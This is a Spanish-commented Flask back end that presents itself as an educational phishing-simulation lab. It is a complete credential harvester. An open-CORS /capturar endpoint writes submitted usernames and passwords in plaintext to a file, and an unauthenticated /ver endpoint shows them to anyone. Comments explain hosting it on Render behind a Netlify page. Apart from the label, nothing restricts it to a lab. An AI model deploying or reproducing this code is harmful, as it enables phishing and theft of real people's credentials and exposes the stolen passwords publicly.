"""
==============================================================
  Laboratorio Educativo de Seguridad Informática
  Backend Flask – Simulación GoPhish
==============================================================
  Endpoints:
    POST /capturar  → guarda credenciales en credenciales.txt
    GET  /ver       → muestra las credenciales capturadas
==============================================================
"""

import os
import json
from datetime import datetime

from flask import Flask, request, jsonify, Response
from flask_cors import CORS

# ── Aplicación ──────────────────────────────────────────────
app = Flask(__name__)

# Permite peticiones desde cualquier origen (necesario para Netlify)
# En producción real restringe origins a tu dominio de Netlify:
#   CORS(app, origins=["https://tu-sitio.netlify.app"])
CORS(app)

# Archivo donde se guardan las credenciales capturadas
CREDENTIALS_FILE = "credenciales.txt"


# ── Helpers ─────────────────────────────────────────────────
def _timestamp() -> str:
    """Devuelve la fecha/hora actual en formato legible."""
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")


def _append_credentials(username: str, password: str) -> None:
    """Agrega una entrada al archivo de credenciales."""
    entry = (
        f"[{_timestamp()}] "
        f"Usuario: {username} | "
        f"Contraseña: {password}\n"
    )
    with open(CREDENTIALS_FILE, "a", encoding="utf-8") as f:
        f.write(entry)


# ── Rutas ────────────────────────────────────────────────────
@app.route("/capturar", methods=["POST"])
def capturar():
    """
    Recibe JSON con 'username' y 'password',
    los persiste en credenciales.txt y responde {"status": "ok"}.
    """
    data = request.get_json(silent=True) or {}

    username = data.get("username", "").strip()
    password = data.get("password", "").strip()

    if not username or not password:
        return jsonify({"status": "error", "message": "Datos incompletos"}), 400

    _append_credentials(username, password)

    print(f"[{_timestamp()}] Capturado → usuario: {username}")  # log de consola

    return jsonify({"status": "ok"}), 200


@app.route("/ver", methods=["GET"])
def ver():
    """
    Devuelve el contenido de credenciales.txt como texto plano.
    Útil para revisar rápidamente desde el navegador.
    """
    if not os.path.exists(CREDENTIALS_FILE):
        return Response(
            "No hay credenciales capturadas aún.\n",
            mimetype="text/plain; charset=utf-8",
        )

    with open(CREDENTIALS_FILE, "r", encoding="utf-8") as f:
        contenido = f.read()

    return Response(contenido, mimetype="text/plain; charset=utf-8")


# ── Health-check (opcional, Render lo usa) ───────────────────
@app.route("/", methods=["GET"])
def health():
    return jsonify({"status": "running", "lab": "Phishing Simulator - Educational"})


# ── Entry point ──────────────────────────────────────────────
if __name__ == "__main__":
    # Render inyecta la variable de entorno PORT
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
